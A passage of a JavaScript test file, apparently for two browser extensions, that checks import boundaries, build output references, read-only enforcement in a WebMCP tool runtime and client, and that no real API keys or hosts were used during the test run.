      for (const { spec, names } of importsOf(file)) {
        assert.ok(spec.startsWith("./") || spec.startsWith("../"), `${file}: ${spec} is not a relative import`);
        const target = resolve(dirname(file), spec);
        assert.ok(existsSync(target), `${file}: ${spec} does not exist`);
        const rel = target.slice(ROOT.length + 1).replaceAll("\\", "/");
        if (rel.startsWith("shared/")) reachesShared = true;
        assert.ok(rel.startsWith("shared/") || rel.startsWith(`${app}/`), `${file} imports ${rel}, which is outside shared/ and ${app}/`);
        const mod = await import(pathToFileURL(target).href);
        for (const n of names) assert.ok(n in mod, `${file}: ${spec} has no export "${n}"`);
      }
    }
    assert.ok(reachesShared, `${app} imports nothing from shared/`);
  }
  for (const dir of ["shared/data", "shared/llm", "shared/web", "shared/decision", "shared/webmcp", "shared/ui", "shared/page", "shared/dictionary", "shared/math", "shared/ontology"]) {
    for (const file of jsFiles(dir)) {
      for (const { spec } of importsOf(file)) {
        const rel = resolve(dirname(file), spec).slice(ROOT.length + 1).replaceAll("\\", "/");
        assert.ok(rel.startsWith("shared/"), `${file} imports ${rel}: shared/ must not depend on an app`);
      }
      assert.ok(!/\bchrome\.[A-Za-z_]/.test(readFileSync(file, "utf8")), `${file} uses chrome.*`);
    }
  }
});

// dist/ is gitignored, so run `npm run build` before `npm test`.
test("E2E-6 build output: every dist/ file a manifest or page refers to exists", () => {
  for (const app of ["agent", "reader"]) {
    const m = readJson(`${app}/manifest.json`);
    const refs = new Set([m.background.service_worker]);
    for (const cs of m.content_scripts ?? []) for (const p of cs.js ?? []) refs.add(p);
    for (const page of [m.side_panel.default_path, m.options_ui.page]) {
      for (const r of stripPolicyLink(readFileSync(join(ROOT, app, page), "utf8")).matchAll(/(?:src|href)\s*=\s*"([^"]+)"/g)) refs.add(r[1]);
    }
    for (const ref of refs) assert.ok(existsSync(join(ROOT, app, ref)), `${app}/${ref} is missing. Run npm run build first.`);
    assert.ok([...refs].every((r) => !r.startsWith("..") && !r.startsWith("/")));
  }
});

/* ---------- E2E-7: shared WebMCP runtime and client ---------- */

function fakeWindow(doc) {
  const listeners = new Set();
  const win = {
    document: doc, navigator: {}, location: { origin: "https://example.com" },
    addEventListener: (t, f) => { if (t === "message") listeners.add(f); },
    removeEventListener: (t, f) => { if (t === "message") listeners.delete(f); },
    postMessage(data) { queueMicrotask(() => { for (const f of [...listeners]) f({ data, source: win }); }); },
  };
  return win;
}

test("E2E-7 WebMCP: the page runtime lists two tools, runs the read-only one, refuses expectReadOnly for the unannotated one, and the client round-trips", async () => {
  const ran = [];
  const mc = {
    getTools: async () => [
      { name: "read_it", description: "reads", inputSchema: { type: "object", properties: {} }, annotations: { readOnlyHint: true }, execute: async (a) => { ran.push(["read_it", a]); return { ok: 1 }; } },
      { name: "change_it", description: "changes", inputSchema: { type: "object", properties: {} }, execute: async (a) => { ran.push(["change_it", a]); return { changed: true }; } },
    ],
  };
  const doc = { modelContext: mc };
  const win = fakeWindow(doc);
  const runtime = webmcp.createPageRuntime({ window: win, document: doc });

  const listed = await runtime.listTools();
  assert.deepEqual(listed.map((t) => [t.name, t.annotations.readOnlyHint, t.frameId]), [["read_it", true, 0], ["change_it", false, 0]]);
  assert.deepEqual(await runtime.executeTool("read_it", { x: 1 }, { expectReadOnly: true }), { ok: 1 });
  await assert.rejects(runtime.executeTool("change_it", {}, { expectReadOnly: true }), /not read-only/);
  assert.deepEqual(ran, [["read_it", { x: 1 }]]);

  runtime.install();
  const client = webmcp.createContentClient({ window: win });
  assert.deepEqual((await client.listTools()).map((t) => t.name), ["read_it", "change_it"]);
  assert.deepEqual(await client.executeTool("read_it", {}, { expectReadOnly: true }), { ok: 1 });
  await assert.rejects(client.executeTool("change_it", {}, { expectReadOnly: true }), /not read-only/);
  assert.deepEqual(await client.executeTool("change_it", {}), { changed: true });
  client.destroy();
});

test("E2E-7 WebMCP, Chrome's Tool interface: Tool objects with no execute run through executeTool(Tool)", async () => {
  const ran = [];
  let current = new Set();
  class Tool {
    #d;
    constructor(d) { this.#d = d; }
    get name() { return this.#d.name; }
    get description() { return this.#d.description; }
    get inputSchema() { return null; }
    get annotations() { return this.#d.annotations ?? null; }
    get source() { return null; }
    run(input) { return this.#d.run(input); }
  }
  const defs = [
    { name: "read_it", description: "reads", annotations: { readOnlyHint: true }, run: (i) => { ran.push(["read_it", i]); return { ok: 1 }; } },
    { name: "change_it", description: "changes", run: (i) => { ran.push(["change_it", i]); return { changed: true }; } },
  ];
  const mc = {
    getTools: async () => { current = new Set(defs.map((d) => new Tool(d))); return [...current]; },
    executeTool: async (tool, input) => {
      if (typeof tool === "string") throw new TypeError("Argument 1 is not a Tool object.");
      if (!current.has(tool)) throw new Error("stale tool");
      return tool.run(input);
    },
  };
  const doc = { modelContext: mc };
  const win = fakeWindow(doc);
  const runtime = webmcp.createPageRuntime({ window: win, document: doc });
  const listed = await runtime.listTools();
  assert.deepEqual(listed.map((t) => [t.name, t.annotations.readOnlyHint, t.inputSchema]), [["read_it", true, { type: "object", properties: {} }], ["change_it", false, { type: "object", properties: {} }]]);
  assert.deepEqual(await runtime.executeTool("read_it", { x: 1 }, { expectReadOnly: true }), { ok: 1 });
  await assert.rejects(runtime.executeTool("change_it", {}, { expectReadOnly: true }), /not read-only/);
  assert.deepEqual(ran, [["read_it", { x: 1 }]]);
  runtime.install();
  const client = webmcp.createContentClient({ window: win });
  assert.deepEqual(await client.executeTool("change_it", { y: 2 }), { changed: true });
  assert.deepEqual(ran.at(-1), ["change_it", { y: 2 }]);
  client.destroy();
});

/* ---------- hermeticity ---------- */

test("H: nothing in this run used a real key, a real host, or an unmatched route", () => {
  assert.deepEqual(unmatched, []);
  for (const c of calls) assert.ok(!Object.values(c.headers).some((v) => /^(Bearer )?(AIza|sk-)/.test(String(v))), `real-looking key sent to ${c.url}`);
  assert.equal(typeof globalThis.indexedDB, "undefined");
});
